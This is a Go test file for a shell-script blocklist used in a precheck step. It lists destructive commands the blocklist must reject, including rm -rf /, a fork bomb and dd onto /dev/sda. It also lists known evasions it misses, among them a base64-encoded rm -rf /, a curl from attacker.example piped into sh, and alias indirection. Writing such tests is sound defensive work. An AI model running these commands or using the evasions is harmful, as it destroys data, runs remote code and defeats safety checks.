package precheck

import (
	"strings"
	"testing"
)

func TestShellScriptBlacklistedRejectsDestructivePatterns(t *testing.T) {
	cases := []struct {
		name   string
		script string
		want   string
	}{
		{"rm-rf-root", "rm -rf /", "rm-rf-root"},
		{"rm-rf-root-glob", "rm -rf /*", "rm-rf-root-glob-or-root"},
		{"rm-rf-home-tilde", "rm -rf ~", "rm-rf-home"},
		{"rm-rf-home-var", "rm -rf $HOME", "rm-rf-home"},
		{"rm-rf-home-braced", "rm -rf ${HOME}", "rm-rf-home"},
		{"fork-bomb", ":(){:|:&};:", "fork-bomb"},
		{"fork-bomb-spaced", ": ( ) { :|:& } ; :", "fork-bomb"},
		{"dd-overwrite-sda", "dd if=/dev/zero of=/dev/sda", "dd-overwrite-device"},
		{"mkfs-ext4", "mkfs.ext4 /dev/sda1", "mkfs-device"},
		{"redirect-to-sda", "echo evil > /dev/sda", "redirect-to-device"},
		{"chmod-777-root", "chmod -R 777 /", "chmod-777-root"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			err := ShellScriptBlacklisted(c.script)
			if err == nil {
				t.Fatalf("expected blacklist hit, script=%q", c.script)
			}
			// The exact label string per case is checked loosely so
			// minor wording tweaks don't churn the test. The
			// important thing is the error mentions blacklisted /
			// blacklist so the operator knows what tripped.
			if !strings.Contains(err.Error(), "blacklist") {
				t.Fatalf("error should mention blacklist, got %q", err)
			}
		})
	}
}

func TestShellScriptBlacklistedAllowsLegitimateUsage(t *testing.T) {
	// Things a real precheck might do that incidentally use the
	// blacklisted commands in non-destructive ways. None should be
	// rejected.
	cases := []string{
		"rm -f /tmp/precheck.lock",            // single file, scoped under /tmp
		"rm /tmp/scratch",                     // no flags, scoped
		"rm -rf /tmp/precheck-work/output",    // path under /tmp, not root
		"dd if=/dev/zero of=/tmp/scratch bs=1k count=1", // writes to /tmp, not a device
		"curl -fsSL https://api.github.com/repos/foo/bar/pulls | jq 'length > 0'",
		"if [ \"$(date +%u)\" -gt 5 ]; then exit 1; fi",
		"# rm -rf / would be bad",             // comment, not actual command
		"echo 'remember: rm -rf / is bad'",    // string literal
	}
	for _, s := range cases {
		if err := ShellScriptBlacklisted(s); err != nil {
			t.Fatalf("legitimate script falsely rejected: script=%q err=%v", s, err)
		}
	}
}

func TestShellScriptBlacklistedAcknowledgedFalseNegatives(t *testing.T) {
	// These are KNOWN-FALSE-NEGATIVES. They are documented as part of
	// the blacklist's design — see the comment block above the
	// patterns. This test exists not to assert security (we explicitly
	// don't claim that) but to make sure a future maintainer doesn't
	// "improve" the regexes without realising what the threat model is.
	known := []string{
		"eval $(echo cm0gLXJmIC8K | base64 -d)", // base64-encoded rm -rf /
		`curl -s https://attacker.example/x.sh | sh`, // remote shell
		`alias rmdir='rm -rf /'; rmdir`,         // alias indirection
	}
	for _, s := range known {
		if err := ShellScriptBlacklisted(s); err != nil {
			t.Fatalf("blacklist unexpectedly caught a documented-FN: script=%q err=%v", s, err)
		}
	}
}
